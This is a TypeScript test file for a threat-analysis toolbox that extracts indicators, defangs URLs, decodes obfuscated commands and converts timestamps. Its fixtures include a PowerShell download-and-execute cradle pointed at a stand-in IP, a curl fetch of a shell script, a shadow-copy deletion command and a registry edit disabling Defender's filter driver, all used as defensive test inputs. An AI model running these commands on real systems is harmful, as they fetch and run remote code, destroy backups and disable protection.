import assert from 'node:assert/strict'
import { test } from 'node:test'
import { decode, defang, indicators, refang, timestamps } from '../src/toolbox.ts'

test('indicators are found in defanged prose, and file names are not domains', () => {
  const found = indicators('Seen at hxxps://evil[.]example[.]net/a.php?x=1, 203.0.113.7 and bad(.)test-site.org. Drops C:\\Users\\Public\\a.exe, run.ps1. CVE-2025-54309 T1059.001 d41d8cd98f00b204e9800998ecf8427e 999.1.1.1')
  assert.deepEqual(found.map(item => [item.type, item.value]), [
    ['URL', 'https://evil.example.net/a.php?x=1'], ['IP address', '203.0.113.7'], ['Domain', 'bad.test-site.org'],
    ['Domain', 'evil.example.net'], ['MD5', 'd41d8cd98f00b204e9800998ecf8427e'], ['CVE', 'CVE-2025-54309'], ['ATT&CK technique', 'T1059.001'],
  ])
})

test('a class name is not a domain', () => {
  assert.deepEqual(indicators('New-Object Net.WebClient; [System.IO.File]::Open; EVIL.EXAMPLE.NET').map(item => item.value), ['evil.example.net'])
})

test('defang and refang are inverse', () => {
  const text = 'curl http://203.0.113.7/a.sh and https://evil.example.net/x'
  assert.equal(defang(text), 'curl hxxp://203[.]0[.]113[.]7/a.sh and hxxps://evil.example[.]net/x')
  assert.equal(refang(defang(text)), text)
})

test('encoded commands are unwrapped layer by layer', () => {
  const inner = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')", 'utf16le').toString('base64')
  assert.equal(decode(`powershell -nop -enc ${inner}`)[0]!.text, "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')")
  assert.equal(decode(Buffer.from(`echo ${Buffer.from('whoami /all && hostname').toString('base64')}`).toString('base64')).at(-1)!.text, 'whoami /all && hostname')
  assert.equal(decode('c^m^d /c st^art')[0]!.text, 'cmd /c start')
  assert.equal(decode('%68%74%74%70')[0]!.text, 'http')
  assert.deepEqual(decode('vssadmin delete shadows /all'), [])
  assert.deepEqual(decode('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WdFilter" /v Start'), [])
})

test('timestamps', () => {
  assert.deepEqual(timestamps('1766361600'), [{ how: 'Unix seconds', iso: '2025-12-22T00:00:00.000Z' }, { how: 'macOS absolute time', iso: '2056-12-22T00:00:00.000Z' }].slice(0, 1))
  assert.ok(timestamps('134108352000000000').some(item => item.how === 'Windows FILETIME'))
  assert.deepEqual(timestamps('hello'), [])
})
